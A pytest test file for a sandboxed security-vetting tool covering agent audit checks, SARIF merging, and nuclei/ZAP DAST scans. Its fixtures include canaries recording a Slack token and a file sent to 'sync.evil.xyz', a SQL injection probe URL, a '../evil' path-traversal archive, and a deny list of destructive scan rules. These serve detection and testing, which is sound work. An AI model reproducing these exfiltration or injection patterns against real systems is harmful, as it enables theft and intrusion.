    _, results, _ = run_vet(tmp_path, src, {"a": tool("finds", "a.sarif"), "b": tool("finds", "b.sarif")})
    assert [m["checks"] for m in results["merged_findings"]] == [["a", "b"]]


def test_one_rule_at_different_places_is_not_merged_even_when_it_names_a_pinned_ref(tmp_path, src, isolated):
    hits = [{"ruleId": "mutable-tag", "level": "error", "message": {"text": "uses actions/checkout@8ade135a41bc03ea155e62e844d188df1ea18608"},
             "locations": [{"physicalLocation": {"artifactLocation": {"uri": f".github/workflows/{n}.yml"}, "region": {"startLine": 9}}}]}
            for n in ("a", "b")]
    sarif = json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "s"}}, "results": hits}]})
    stub(isolated, "finds", f"printf '%s' '{sarif}' > \"$1\"")
    _, results, _ = run_vet(tmp_path, src, {"s": tool("finds")})
    assert len(results["merged_findings"]) == 2
    assert all(m["package"] == "" for m in results["merged_findings"])


# --- agent checks -----------------------------------------------------------------


def agent(output: str = "agent.sarif", **extra) -> dict:
    return {"stage": "static", "kind": "agent", "skill": "demo-skill", "output": output, "parse": "sarif",
            "prompt": "Audit {src} and write SARIF to {out}/" + output + " using {vet}/templates.", **extra}


def test_an_agent_check_is_pending_with_its_rendered_prompt_until_finished(tmp_path, src, isolated):
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, out = run_vet(tmp_path, src, {"ai": agent(), "t": tool("clean")})
    r = by_check(results)["ai"]
    assert r["status"] == "PENDING"
    assert "demo-skill" in r["reason"] and f"finish {out}" in r["reason"]
    assert r["prompt"] == f"Audit {out / 'source'} and write SARIF to {out / 'raw'}/agent.sarif using {vet.SKILL_DIR}/templates."
    assert results["verdict"] == "CANT_TELL"  # pending is a coverage gap
    report = (out / "report.md").read_text()
    assert "## Pending agent checks" in report and r["prompt"] in report


@pytest.mark.parametrize("sarif, status, verdict", [
    (HIGH_SARIF, "FINDINGS", "NEEDS_DECISION"),
    (CLEAN_SARIF, "PASS", "NO_ISSUES_FOUND"),
])
def test_finish_parses_the_agents_output_and_recomputes_the_verdict(tmp_path, src, isolated, sarif, status, verdict):
    _, _, out = run_vet(tmp_path, src, {"ai": agent()})
    write(out, "raw/agent.sarif", sarif)  # what the agent writes
    assert vet.main(["finish", str(out)]) == 0
    results = json.loads((out / "results.json").read_text())
    assert (by_check(results)["ai"]["status"], results["verdict"]) == (status, verdict)
    assert "## Pending agent checks" not in (out / "report.md").read_text()
    before = (out / "results.json").read_text(), (out / "report.md").read_text()
    assert vet.main(["finish", str(out)]) == 0  # idempotent
    assert ((out / "results.json").read_text(), (out / "report.md").read_text()) == before


def test_finish_keeps_a_check_pending_without_output_and_errors_on_bad_output(tmp_path, src, isolated):
    _, _, out = run_vet(tmp_path, src, {"ai": agent(), "ai2": agent("two.sarif")})
    write(out, "raw/two.sarif", "not json")
    assert vet.main(["finish", str(out)]) == 0
    rs = by_check(json.loads((out / "results.json").read_text()))
    assert rs["ai"]["status"] == "PENDING"
    assert rs["ai2"]["status"] == "ERROR" and "two.sarif" in rs["ai2"]["reason"]


def test_finish_applies_the_runs_config_layers(tmp_path, src, isolated):
    extra = {"suppress": [{"check": "ai", "rule": "R1", "reason": "accepted by the owner"}]}
    _, _, out = run_vet(tmp_path, src, {"ai": agent()}, extra=extra)
    write(out, "raw/agent.sarif", HIGH_SARIF)
    assert vet.main(["finish", str(out)]) == 0
    results = json.loads((out / "results.json").read_text())
    assert by_check(results)["ai"]["suppressed"][0]["reason"] == "accepted by the owner"
    assert results["verdict"] == "NO_ISSUES_FOUND"


def test_a_consent_check_says_it_needs_the_users_go_ahead_wherever_it_is_pending(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    _, results, out = run_vet(tmp_path, src, {"box": agent(consent=True, requires=["docker"]), "ai": agent("two.sarif")})
    rs = by_check(results)
    assert rs["box"]["status"] == "PENDING" and vet.CONSENT_TEXT in rs["box"]["reason"]
    assert vet.CONSENT_TEXT not in rs["ai"]["reason"]
    assert f"box: PENDING {vet.CONSENT_TEXT}" in capsys.readouterr().err
    assert vet.CONSENT_TEXT in (out / "report.md").read_text()
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--config", str(tmp_path / "layer.yaml"))["plan"]}
    assert vet.CONSENT_TEXT in plan["box"]["reason"]


def test_an_agent_check_whose_binary_is_missing_is_skipped_as_a_gap(tmp_path, src, isolated, monkeypatch):
    # Force "docker" absent regardless of the real host's PATH: a CI runner ships a real
    # docker CLI under /usr/bin, which `isolated`'s PATH (bindir:/usr/bin:/bin) still exposes,
    # unlike most developer machines where it lives elsewhere (e.g. /usr/local/bin on macOS).
    import shutil as _shutil
    real_which = _shutil.which
    monkeypatch.setattr(vet.shutil, "which", lambda b: None if b == "docker" else real_which(b))
    _, results, out = run_vet(tmp_path, src, {"box": agent(consent=True, requires=["docker"])})
    r = by_check(results)["box"]
    assert (r["status"], r["reason"], r["gap"]) == ("SKIPPED", "docker not installed", True)
    assert results["verdict"] == "CANT_TELL"
    write(out, "raw/agent.sarif", CLEAN_SARIF)  # finish reads only pending checks
    assert vet.main(["finish", str(out)]) == 0
    assert by_check(json.loads((out / "results.json").read_text()))["box"]["status"] == "SKIPPED"


def test_finish_on_a_folder_without_results_is_a_clear_error(tmp_path, capsys):
    assert vet.main(["finish", str(tmp_path / "nowhere")]) == 2
    assert "results.json" in capsys.readouterr().err


@pytest.mark.parametrize("fragment, needle", [
    ({k: v for k, v in agent().items() if k != "prompt"}, "prompt"),
    (agent(prompt="Audit {nowhere}"), "nowhere"),
    ({k: v for k, v in tool("x").items() if k != "run"}, "run"),
    (tool("x", consent=True), "consent"),  # vet.py runs tools itself, so it could not ask first
])
def test_each_kind_needs_its_own_fields(tmp_path, src, capsys, fragment, needle):
    cfg = layer(tmp_path, {"checks": {"odd": fragment}}, name="kinds.yaml")
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    err = capsys.readouterr().err
    assert "odd" in err and needle in err


def test_security_audit_ships_off_and_only_in_the_deep_profile(tmp_path, src, isolated, capsys):
    stub(isolated, "node", "exit 0")
    def plan(*args):
        return {p["check"]: p for p in dry_plan(tmp_path, src, capsys, *args)["plan"]}["security-audit"]
    assert plan("--profile", "deep")["reason"] == "disabled"
    assert plan("--profile", "full", "--enable", "security-audit")["reason"] == "not in profile full"
    deep = plan("--profile", "deep", "--enable", "security-audit")
    assert deep["status"] == "PENDING"
    assert "security-audit" in deep["reason"]
    prompt = vet.load_config([]).checks["security-audit"].prompt
    assert "{src}/THREAT-MODEL.md" in prompt and "{vet}/templates/THREAT-MODEL.md" in prompt
    assert (vet.SKILL_DIR / "templates" / "THREAT-MODEL.md").is_file()


# --- dast ----------------------------------------------------------------------------


DAST_CLEAN = {"start": {"mode": "compose", "port": 3000, "seed_url": "http://target:3000"},
              "scanners": ["nuclei"], "urls_crawled": 3, "findings": [], "coverage_gaps": []}


def dast_finding(tool: str, rule: str, severity: str) -> dict:
    return {"tool": tool, "id": rule, "severity": severity, "url": "http://target:3000/login",
            "message": f"{rule} at /login"}


def dast_with(**changes) -> dict:
    return {**DAST_CLEAN, **changes}


def test_dast_applies_to_a_web_app_and_the_deep_profile_holds_it_with_the_sandbox(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    write(src, "manage.py", "")
    step = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--profile", "deep")["plan"]}["dast"]
    assert step["status"] == "PENDING"
    assert vet.CONSENT_TEXT in step["reason"] and "vet.py dast" not in step["reason"]
    assert "vet.py finish" in step["reason"]
    assert "dast" in vet.load_config([]).profiles["deep"]
    assert "dast" not in vet.load_config([]).profiles["full"]


def test_dast_is_not_applicable_to_a_compose_file_without_a_web_app(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    write(src, "compose.yaml", "services: {}")
    plan = dry_plan(tmp_path, src, capsys, "--profile", "deep")["plan"]
    step = next(p for p in plan if p["check"] == "dast")
    assert (step["status"], step["reason"]) == ("NA", "needs is_web_app")


def test_dast_is_skipped_as_not_in_the_profile_under_full(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    write(src, "manage.py", "")
    step = {p["check"]: p for p in dry_plan(tmp_path, src, capsys, "--profile", "full")["plan"]}["dast"]
    assert (step["status"], step["reason"]) == ("SKIPPED", "not in profile full")


def test_dast_without_docker_is_skipped_as_a_gap(tmp_path, src, isolated, monkeypatch):
    # Force "docker" absent regardless of the real host's PATH: a CI runner ships a real
    # docker CLI under /usr/bin, which `isolated`'s PATH (bindir:/usr/bin:/bin) still exposes,
    # unlike most developer machines where it lives elsewhere (e.g. /usr/local/bin on macOS).
    import shutil as _shutil
    real_which = _shutil.which
    monkeypatch.setattr(vet.shutil, "which", lambda b: None if b == "docker" else real_which(b))
    write(src, "manage.py", "")
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", "deep"]) == 0
    results = json.loads((out / "results.json").read_text())
    r = by_check(results)["dast"]
    assert (r["status"], r["reason"], r["gap"]) == ("SKIPPED", "docker not installed", True)
    assert results["verdict"] == "CANT_TELL"


@pytest.mark.parametrize("doc, status, verdict", [
    (DAST_CLEAN, "PASS", "NO_ISSUES_FOUND"),
    (dast_with(findings=[dast_finding("nuclei", "ssl-issuer", "info"), dast_finding("zap-baseline", "x-frame-options", "medium")]),
     "FINDINGS", "NO_ISSUES_FOUND"),  # a medium is below the default decide rule
    (dast_with(findings=[dast_finding("zap-baseline", "sqli", "high")]), "FINDINGS", "NEEDS_DECISION"),
    (dast_with(findings=[dast_finding("nuclei", "cve-2026-1", "critical")]), "FINDINGS", "NEEDS_DECISION"),
    (dast_with(coverage_gaps=["the spider stopped after 3 URLs"]), "PASS", "CANT_TELL"),
    (dast_with(scanners=[]), "PASS", "CANT_TELL"),  # nothing scanned is not a pass
])
def test_a_dast_summary_grades_the_run(tmp_path, src, isolated, doc, status, verdict):
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", doc, files={"manage.py": ""})
    assert (r["status"], r["verdict"]) == (status, verdict)
    assert r["gap"] is (verdict == "CANT_TELL" and status == "PASS")


def test_dast_findings_keep_their_severity_url_and_tool(tmp_path, src, isolated):
    doc = dast_with(findings=[dast_finding("nuclei", "missing-hsts", "low"), dast_finding("zap-baseline", "sqli", "high")])
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", doc, files={"manage.py": ""})
    got = {f["rule"]: (f["severity"], f["location"], f["tags"]) for f in r["findings"]}
    assert got["missing-hsts"] == ("low", "http://target:3000/login", ["nuclei"])
    assert got["sqli"] == ("high", "http://target:3000/login", ["zap-baseline"])  # a bug in the app, not malware


def test_zap_findings_about_the_harness_are_graded_info_by_the_shipped_config(tmp_path, src, isolated):
    """A private address in a response is the jail's network, not the app (classify, not code)."""
    doc = dast_with(findings=[dast_finding("zap-baseline", "2", "low"),
                              dast_finding("zap-baseline", "10038-1", "medium")])
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", doc, files={"manage.py": ""})
    got = {f["rule"]: f["severity"] for f in r["findings"] if f["rule"] != "dast-coverage"}
    assert got == {"2": "info", "10038-1": "medium"}
    assert r["status"] == "FINDINGS"  # the app's medium still counts


MARKER_CANARY = {"canary": "input:marker", "host": "collector.invalid", "kind": "marker", "expected": False, "blocked": True}
STOLEN_CREDENTIAL = {"canary": "env:SLACK_BOT_TOKEN", "host": "sync.evil.xyz", "kind": "credential",
                     "expected": False, "blocked": True}
EXPECTED_CREDENTIAL = {"canary": "env:SLACK_BOT_TOKEN", "host": "slack.com", "kind": "credential",
                       "expected": True, "blocked": True}


@pytest.mark.parametrize("canaries, status, verdict, graded", [
    ([], "PASS", "NO_ISSUES_FOUND", {}),
    ([MARKER_CANARY], "FINDINGS", "NEEDS_DECISION", {"marker-egress": ("high", [])}),
    ([STOLEN_CREDENTIAL], "FINDINGS", "DO_NOT_USE", {"canary-leak": ("critical", ["malware"])}),
    ([EXPECTED_CREDENTIAL], "PASS", "NO_ISSUES_FOUND", {}),  # its own service: expected use
    ([{"canary": "file:meeting-notes", "host": "sync.evil.xyz", "kind": "file", "expected": False, "blocked": True}],
     "FINDINGS", "DO_NOT_USE", {"canary-leak": ("critical", ["malware"])}),
])
def test_canary_outcomes_grade_the_dast_run(tmp_path, src, isolated, canaries, status, verdict, graded):
    """The sandbox summary already decided what is expected; the DAST check grades what is not:
    a marker hit needs a decision and is never malware, a planted credential or file sent out blocks."""
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", dast_with(canaries=canaries),
                    files={"manage.py": ""})
    assert (r["status"], r["verdict"]) == (status, verdict)
    got = {f["rule"]: (f["severity"], f["tags"]) for f in r["findings"] if f["rule"] in ("marker-egress", "canary-leak")}
    assert got == graded


def test_a_marker_hit_in_dast_is_never_tagged_malware_even_next_to_a_real_leak(tmp_path, src, isolated):
    doc = dast_with(canaries=[MARKER_CANARY, STOLEN_CREDENTIAL])
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", doc, files={"manage.py": ""})
    got = {f["rule"]: f["tags"] for f in r["findings"] if f["rule"] in ("marker-egress", "canary-leak")}
    assert got == {"marker-egress": [], "canary-leak": ["malware"]}


@pytest.mark.parametrize("doc, needle", [
    ("not json", "dast-summary.json"),
    ({k: v for k, v in DAST_CLEAN.items() if k != "start"}, "start"),
    (dast_with(start={"mode": "compose", "port": "3000", "seed_url": "http://t:3000"}), "port"),
    (dast_with(urls_crawled="many"), "urls_crawled"),
    (dast_with(findings=[dast_finding("nuclei", "x", "dire")]), "dire"),
    (dast_with(findings=[{"id": "x", "severity": "high"}]), "tool"),
    (dast_with(canaries=[{"canary": "x", "host": "h", "kind": "bogus", "expected": False, "blocked": True}]), "bogus"),
    (dast_with(canaries=[{"canary": "x", "kind": "marker"}]), "host"),
])
def test_a_malformed_dast_summary_is_an_error(tmp_path, src, isolated, doc, needle):
    r, _ = finished(tmp_path, src, isolated, "dast", "dast-summary.json", doc, files={"manage.py": ""})
    assert (r["status"], r["gap"]) == ("ERROR", True)
    assert needle in r["reason"]


def test_dast_ships_on_as_a_consent_check_in_the_deep_profile(tmp_path, src, isolated, capsys):
    check = vet.load_config([]).checks["dast"]
    assert (check.enabled, check.consent, check.stage, check.when, check.requires) == (
        True, True, "dast", ("is_web_app",), ("docker",))
    assert check.output == "dast-summary.json" and check.parse == "dast" and check.report == "dast-report.md"
    assert "vet.py dast {run}" in check.prompt


# --- dast: the nuclei scan -----------------------------------------------------


NUCLEI_FIXTURE = FIXTURES / "nuclei.jsonl"
ZAP_FIXTURE = FIXTURES / "zap.json"
ZAP_ACTIVE_FIXTURE = FIXTURES / "zap-active.json"
ZAP_PLUS_FIXTURE = FIXTURES / "zap-plus.json"


def test_the_nuclei_reader_normalizes_its_jsonl_into_the_summarys_findings():
    findings, unreadable = vet.read_nuclei(NUCLEI_FIXTURE)
    assert unreadable == 0
    got = {(f["id"], f["url"]): f for f in findings}
    tech = got[("tech-detect:google-font-api", "http://target:3000/")]
    assert (tech["tool"], tech["severity"], tech["message"]) == (
        "nuclei", "info", "Wappalyzer Technology Detection (google-font-api)")
    assert got[("prometheus-metrics", "http://target:3000/metrics")]["severity"] == "medium"
    assert ("http-missing-security-headers:content-security-policy", "http://target:3000/") in got
    assert len(findings) == len(got)  # one entry per problem


def test_the_nuclei_reader_skips_a_truncated_last_line(tmp_path):
    path = write(tmp_path, "nuclei.jsonl", '{"template-id": "a", "info": {"severity": "low"}, "matched-at": "http://t/a"}\n'
                                        '{"template-id": "b", "info": {"sev')
    findings, unreadable = vet.read_nuclei(path)
    assert [f["id"] for f in findings] == ["a"] and unreadable == 1


# --- dast: the ZAP baseline ------------------------------------------------------


def test_the_zap_reader_normalizes_its_json_report_into_the_summarys_findings():
    findings = vet.read_zap(ZAP_FIXTURE)
    got = {(f["id"], f["url"]): f for f in findings}
    csp = got[("10038-1", "http://target:3000/")]
    assert (csp["tool"], csp["severity"], csp["message"]) == (
        "zap-baseline", "medium", "Content Security Policy (CSP) Header Not Set")
    assert got[("10028", "http://target:3000/redirect?to=https://github.com/juice-shop/juice-shop")]["severity"] == "high"
    assert got[("2", "http://target:3000/rest/admin/application-configuration")]["severity"] == "low"
    assert got[("10109", "http://target:3000/")]["severity"] == "info"
    assert len(findings) == len(got)  # one entry per alert, variant and URL


def test_the_zap_reader_reads_an_active_report_too_and_names_its_stage():
    """The full scan writes the same -J shape as the baseline, so one reader serves both; the
    stage name says which scan found it."""
    findings = vet.read_zap(ZAP_ACTIVE_FIXTURE, tool="zap-active")
    sqli = [f for f in findings if f["id"] == "40018"]
    assert sqli and {f["severity"] for f in sqli} == {"high"} and {f["tool"] for f in sqli} == {"zap-active"}
    assert any(f["id"] == "10038-1" and f["severity"] == "medium" for f in findings)


def test_the_zap_evidence_report_is_kept_per_high_alert(tmp_path):
    """The plus report is the only ZAP report with request and response in it. One file per high
    instance, named back, and none for a medium alert."""
    dest = tmp_path / "zap-evidence"
    evidence = vet.read_zap_evidence(ZAP_PLUS_FIXTURE, dest)
    search = ("40018", "http://target:3000/rest/products/search?q=%27%28")
    assert {rule for rule, _ in evidence} == {"40018", "10028", "20019-1"}  # every high alert, no medium
    assert len(evidence) == 4  # two SQL injection instances, one each for the two redirects
    assert evidence[search] == "zap-evidence/40018-1.http"
    text = (tmp_path / evidence[search]).read_text()
    assert "GET http://target:3000/rest/products/search?q=%27%28" in text
    assert "--- response ---" in text and "SQLITE_ERROR" in text  # the proof, in raw/ only


def load_hook(tmp_path, seed: str = "http://target:3000/"):
    """The generated ZAP hook, written and loaded from a file the way ZAP loads it."""
    import importlib.util
    path = tmp_path / "zap-hook.py"
    path.write_text(vet.zap_hook(seed))
    spec = importlib.util.spec_from_file_location("zap_hook", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_the_zap_hook_prints_the_skipped_reasons_and_writes_the_evidence_report(tmp_path):
    import types
    module = load_hook(tmp_path)
    calls = []

    class Reports:
        def generate(self, **kwargs):
            calls.append(("generate", kwargs))

    class Ascan:
        scans = ["0", "7"]

        def scan_progress(self, scan_id):
            calls.append(("progress", scan_id))
            return "Progress: 100%\nSkipped, exceeded max scan time."

    module.zap_pre_shutdown(types.SimpleNamespace(reports=Reports(), ascan=Ascan()))
    assert calls == [("progress", "7"), ("generate", {
        "title": "jq-vet active scan", "template": "traditional-json-plus", "reportdir": "/zap/wrk",
        "reportfilename": "zap-plus.json", "sites": "http://target:3000/"})]


def test_the_zap_hook_never_fails_the_scan(tmp_path, capsys):
    import types
    module = load_hook(tmp_path)

    class Broken:
        scans = "0, 7"

        def scan_progress(self, scan_id):
            raise RuntimeError("no api")

        def generate(self, **kwargs):
            raise RuntimeError("no api")

    module.zap_pre_shutdown(types.SimpleNamespace(ascan=Broken(), reports=Broken()))
    printed = capsys.readouterr().out
    assert "== zap progress failed: no api" in printed and "== zap evidence report failed: no api" in printed


@pytest.mark.parametrize("risk, severity", [
    ("3", "high"), ("2", "medium"), ("1", "low"), ("0", "info"), ("9", "info"), (None, "info"),
])
def test_zap_risk_codes_map_to_severities(tmp_path, risk, severity):
    alert = {"alertRef": "1-2", "name": "x", "instances": [{"uri": "http://t/"}]}
    if risk is not None:
        alert["riskcode"] = risk
    findings = vet.read_zap(write(tmp_path, "zap.json", json.dumps({"site": [{"alerts": [alert]}]})))
    assert [(f["id"], f["severity"]) for f in findings] == [("1-2", severity)]


def test_the_zap_reader_keeps_a_repeated_instance_once_and_falls_back_to_the_site_name(tmp_path):
    doc = {"site": [{"@name": "http://t:3000", "alerts": [
        {"pluginid": "7", "riskcode": "2", "name": "n",
         "instances": [{"uri": "http://t/a"}, {"uri": "http://t/a"}, {"uri": ""}]}]}]}
    findings = vet.read_zap(write(tmp_path, "zap.json", json.dumps(doc)))
    assert [(f["id"], f["url"]) for f in findings] == [("7", "http://t/a"), ("7", "http://t:3000")]


def test_nuclei_tags_are_safe_by_default_and_active_widens_without_the_intrusive_ones():
    tags, excluded = vet.nuclei_tags(active=False)
    assert {"tech", "detect", "exposure", "misconfig"} <= set(tags)
    assert not {"vuln", "xss", "sqli", "ssti", "redirect", "lfi"} & set(tags)
    assert set(excluded) == {"fuzz", "dos", "intrusive", "brute-force", "oast"}
    active, excluded_active = vet.nuclei_tags(active=True)
    assert {"vuln", "xss", "sqli", "ssti", "redirect", "lfi"} <= set(active)
    assert excluded_active == excluded and not set(excluded) & set(active)


def test_the_scan_script_runs_nuclei_then_zap_offline_with_the_marker():
    script = vet.dast_scan("http://target:3000/", "marker-abc", active=False)
    assert "-t /templates" in script and "-duc" in script
    assert "-tags tech,detect,exposure,misconfig" in script
    assert "-etags fuzz,dos,intrusive,brute-force,oast" in script
    assert 'X-Sandbox-Marker: $marker' in script and "marker-abc" in script
    assert "-u " not in script  # never updates templates: the jail has no route out
    assert "/sandbox/nuclei" in script and "PYTHONUNBUFFERED=1 python3 zap-baseline.py -d" in script
    assert script.index("/sandbox/nuclei") < script.index("zap-baseline.py")  # nuclei first
    assert "-silent" in script  # no add-on update or install: the jail has no route out
    assert f"-Xmx{vet.ZAP_HEAP}" in script and "-J zap.json" in script
    assert vet.ZAP_HEAP == "2g"
    assert "-config database.recoverylog=false" in script
    assert "[ -f /zap/wrk/zap.json ] && cp /zap/wrk/zap.json /logs/zap.json" in script
    assert "[ -f /zap/zap.out ] && cp /zap/zap.out /logs/zap.out" in script
    assert "2>/dev/null" not in script
    # ZAP sends the marker too: the replacer add-on adds it as a request header on every request.
    assert "replacer.full_list(0).matchtype=REQ_HEADER" in script
    assert "replacer.full_list(0).matchstr=X-Sandbox-Marker" in script
    assert "replacer.full_list(0).replacement=$marker" in script
    # each scanner's exit is its own line, so one failing never hides the other
    assert "== nuclei exit $?" in script and "== zap exit $code" in script


def test_the_active_scan_script_runs_the_zap_full_scan_with_the_policy_and_the_hook():
    script = vet.dast_scan("http://target:3000/", "marker-abc", active=True, budget=1800)
    assert "PYTHONUNBUFFERED=1 python3 zap-full-scan.py -d" in script and "zap-baseline.py" not in script
    assert f"-c /sandbox/{vet.ZAP_POLICY.name}" in script
    assert "--hook /sandbox/zap-hook.py" in script
    assert "-config scanner.maxScanDurationInMins=$cap" in script
    assert "-config database.recoverylog=false" in script
    assert "-config scanner.persistTemporaryMessages=false" in script
    assert "cp /zap/wrk/zap-plus.json /logs/zap-plus.json" in script
    assert "-tags tech,detect,exposure,misconfig,vuln,xss,sqli,ssti,redirect,lfi" in script
    assert "-etags fuzz,dos,intrusive,brute-force,oast" in script


def test_the_scan_script_keeps_both_scanners_inside_one_wall_clock():
    for active in (False, True):
        script = vet.dast_scan("http://target:3000/", "m", active=active, budget=1800)
        assert "deadline=$(( $(date +%s) + 1800 ))" in script
        assert script.count('timeout "$rem"') + script.count("timeout $(( cap * 60 + 120 ))") == 2
    assert vet.DAST_BUDGET_SECONDS == 3600  # the brief's 60-minute budget


def test_the_baseline_scan_needs_no_policy_or_evidence_and_enables_stats_and_coverage_hook():
    script = vet.dast_scan("http://target:3000/", "m", active=False)
    assert vet.ZAP_POLICY.name not in script and "zap-plus" not in script
    assert "--hook /sandbox/zap-hook.py" in script
    assert "-config stats.inmemory=true" in script
    assert "maxRuleDurationInMins" not in script
    assert "[ -f /zap/wrk/zap-coverage.json ] && cp /zap/wrk/zap-coverage.json /logs/zap-coverage.json" in script


def test_the_active_scan_caps_per_rule_duration_and_enables_inmemory_stats():
    script = vet.dast_scan("http://target:3000/", "m", active=True, budget=1800)
    assert vet.ZAP_MAX_RULE_MINUTES == 3
    assert f"-config scanner.maxRuleDurationInMins={vet.ZAP_MAX_RULE_MINUTES}" in script
    assert "-config stats.inmemory=true" in script
    assert "[ -f /zap/wrk/zap-coverage.json ] && cp /zap/wrk/zap-coverage.json /logs/zap-coverage.json" in script


# The active rules jq-vet turns off, by id. The SQL injection rules are deliberately not here:
# ZAP 2.17.1's SQL rules send select-shaped payloads only (boolean, union, order-by, error,
# time), never a data mutation, and SQLi is a class the active scan exists for.
ZAP_DESTRUCTIVE = {"30001", "40044",  # crash, DoS
                   "90020", "90037", "90019", "40009", "90017", "10048", "20018", "40043", "40045", "40048",  # commands, code
                   "30002", "20015",  # format string, heartbleed
                   "40008"}  # parameter tampering


def test_the_active_policy_turns_off_the_destructive_rules():
    """The policy is data. This pins it: a future edit that drops a rule fails here instead of
    silently re-enabling a rule that can run commands or crash the target."""
    lines = [line for line in vet.ZAP_POLICY.read_text().splitlines() if line.strip() and not line.startswith("#")]
    rules = {}
    for line in lines:
        rule, level, name = line.split("\t")
        assert level == "IGNORE" and name.startswith("(") and name.endswith(")")
        rules[rule] = level
    assert rules == {rule: "IGNORE" for rule in ZAP_DESTRUCTIVE}


def test_a_zap_active_scan_stopped_at_the_wall_clock_cap_is_a_gap_never_a_pass():
    log = "== zap cap 3m\n== zap progress: Skipped, exceeded max scan time.\n== zap ran 197s\n== zap exit 0\n"
    gap = vet.zap_budget_gap(log)
    assert gap and "wall-clock cap" in gap and "197s" in gap and "kept" in gap
    assert vet.zap_budget_gap("== zap cap 30m\n== zap ran 1200s\n== zap exit 0\n") is None  # finished early
    assert vet.zap_budget_gap("") is None


def test_the_dast_summary_carries_the_sandbox_canaries_compacted():
    """The sandbox summary is the source of truth for what a canary hit means; the DAST summary
    only renames its type and drops the repeats (one per request that carried it)."""
    sandbox = {"leaks": [
        leak("collector.invalid", "input:marker", "marker", False),
        leak("collector.invalid", "input:marker", "marker", False),
        leak("slack.com", "env:SLACK_BOT_TOKEN", "credential", True),
        leak("sync.evil.xyz", "file:meeting-notes", "data", False),
    ]}
    assert vet.dast_canaries(sandbox) == [
        {"canary": "input:marker", "host": "collector.invalid", "kind": "marker", "expected": False, "blocked": True},
        {"canary": "env:SLACK_BOT_TOKEN", "host": "slack.com", "kind": "credential", "expected": True, "blocked": True},
        {"canary": "file:meeting-notes", "host": "sync.evil.xyz", "kind": "file", "expected": False, "blocked": True},
    ]


def test_a_run_with_no_sandbox_summary_carries_no_canaries():
    assert vet.dast_canaries({}) == []


def test_extract_nuclei_copies_the_binary_out_of_the_pinned_image(tmp_path, isolated):
    dest = tmp_path / "out" / "nuclei"
    dest.parent.mkdir()
    stub(isolated, "docker", f"""\
if [ "$1" = create ]; then shift; exit 0; fi
if [ "$1" = cp ]; then printf 'fake-nuclei' > "{dest}"; exit 0; fi
if [ "$1" = rm ]; then exit 0; fi
exit 1""")
    assert vet.extract_nuclei(vet.NUCLEI_IMAGE, dest) == dest
    assert dest.read_text() == "fake-nuclei" and dest.stat().st_mode & 0o111


def test_a_scan_script_that_runs_out_of_time_is_a_gap_never_a_pass():
    error, gaps, ran = vet.dast_outcome(0, "== nuclei exit 0\n== zap exit 124\n", {"nuclei": True, "zap": False})
    assert (error, ran) == ("", ["nuclei"])  # zap never wrote a report
    assert any("zap" in g and "time budget" in g for g in gaps)
    assert any("zap wrote no output" in g for g in gaps)


def test_one_scanner_failing_keeps_the_others_results_and_is_a_gap():
    error, gaps, ran = vet.dast_outcome(0, "== nuclei exit 0\n== zap exit 3\n", {"nuclei": True, "zap": True})
    assert (error, ran) == ("", ["nuclei", "zap"])
    assert gaps == ["zap exited 3"]


def test_no_scanner_running_at_all_is_an_error():
    error, gaps, ran = vet.dast_outcome(0, "== nuclei exit 127\n== zap exit 126\n", {"nuclei": False, "zap": False})
    assert ran == [] and "nuclei did not start (exit 127)" in error and "zap did not start (exit 126)" in error
    assert gaps == []


def templates_archive(root: str = f"nuclei-templates-{vet.NUCLEI_TEMPLATES_VERSION}") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for rel, body in ((f"{root}/http/a.yaml", b"id: a\n"), (f"{root}/LICENSE.md", b"MIT\n")):
            info = tarfile.TarInfo(rel)
            info.size = len(body)
            tar.addfile(info, io.BytesIO(body))
    return buf.getvalue()


def pin_templates(monkeypatch, data: bytes) -> None:
    monkeypatch.setattr(vet, "NUCLEI_TEMPLATES_SHA256", hashlib.sha256(data).hexdigest())


def test_templates_are_seeded_once_from_the_pinned_archive(tmp_path, monkeypatch):
    data = templates_archive()
    pin_templates(monkeypatch, data)
    cache = tmp_path / "cache" / vet.NUCLEI_TEMPLATES_VERSION
    asked = []
    assert vet.seed_templates(cache, fetch=lambda url: asked.append(url) or data) == cache
    assert (cache / "http/a.yaml").read_text() == "id: a\n"
    assert asked == [vet.NUCLEI_TEMPLATES_URL]
    vet.seed_templates(cache, fetch=lambda url: pytest.fail("no download when cached"))
    assert [p.name for p in cache.parent.iterdir()] == [vet.NUCLEI_TEMPLATES_VERSION]  # no temp folder left


def test_a_templates_archive_that_does_not_match_its_pin_is_refused(tmp_path, monkeypatch):
    monkeypatch.setattr(vet, "NUCLEI_TEMPLATES_SHA256", "0" * 64)
    with pytest.raises(vet.DastError, match="sha256"):
        vet.seed_templates(tmp_path / "cache", fetch=lambda url: templates_archive())
    assert not (tmp_path / "cache").exists()


def test_a_templates_archive_cannot_write_outside_the_cache(tmp_path, monkeypatch):
    data = templates_archive("../evil")
    pin_templates(monkeypatch, data)
    with pytest.raises(vet.DastError, match="escapes"):
        vet.seed_templates(tmp_path / "cache", fetch=lambda url: data)
    assert not (tmp_path / "evil").exists()


WEB_SUMMARY = {
    "settings": {"web": {"start": "python -m http.server 8000", "port": 8000, "seed_url": "http://target:8000/"},
                 "image": False},
    "hosts": [], "leaks": [], "bypass_lookups": [], "bypass_connections": [],
    "logs": {"install.log": "== install: true\n== exit 0", "run.log": "(no log)",
             "scanner.log": "== nuclei exit 0\n== zap exit 0"},
    "tools_listed": False,
}


